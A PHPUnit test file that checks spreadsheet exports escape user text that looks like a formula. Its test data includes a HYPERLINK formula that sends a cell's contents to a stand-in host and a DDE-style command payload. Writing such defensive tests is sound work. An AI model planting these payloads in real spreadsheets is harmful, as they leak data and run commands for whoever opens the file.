<?php

namespace Tests\Unit\Exports;

use App\Exports\SpreadsheetCellValue;
use App\Exports\StreamingXlsxXml;
use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\Spreadsheet;
use PHPUnit\Framework\TestCase;

/**
 * SEC-13: user text in exports must not become a formula.
 */
class SpreadsheetFormulaInjectionTest extends TestCase
{
    public function test_text_that_looks_like_a_formula_is_written_as_text(): void
    {
        $payloads = [
            '=HYPERLINK("https://example.test/?d="&A2,"Open details")',
            '+1+cmd|calc!A0',
            '-2+3',
            '@SUM(A1:A2)',
            "\t=1+1",
            "\r=1+1",
        ];

        $sheet = (new Spreadsheet())->getActiveSheet();
        $sheet->fromArray([array_map([SpreadsheetCellValue::class, 'forExport'], $payloads)]);

        foreach ($payloads as $index => $payload) {
            $cell = $sheet->getCell([$index + 1, 1]);
            $this->assertSame(DataType::TYPE_STRING, $cell->getDataType(), $payload);
            // PhpSpreadsheet stores a lone carriage return as a line feed.
            $this->assertSame("'".str_replace("\r", "\n", $payload), $cell->getValue());
        }
    }

    public function test_numbers_and_ordinary_text_are_unchanged(): void
    {
        $this->assertSame('-12.50', SpreadsheetCellValue::forExport('-12.50'));
        $this->assertSame(-3, SpreadsheetCellValue::forExport(-3));
        $this->assertSame('Pump room 2', SpreadsheetCellValue::forExport('Pump room 2'));
        $this->assertSame('a=b', SpreadsheetCellValue::forExport('a=b'));
        $this->assertSame('', SpreadsheetCellValue::forExport(null));
    }

    public function test_streaming_exports_get_the_same_protection(): void
    {
        $xml = StreamingXlsxXml::cellXml(1, 2, '=1+1');

        $this->assertStringContainsString("<t xml:space=\"preserve\">&apos;=1+1</t>", $xml);
        $this->assertStringNotContainsString('<f>', $xml);
    }
}
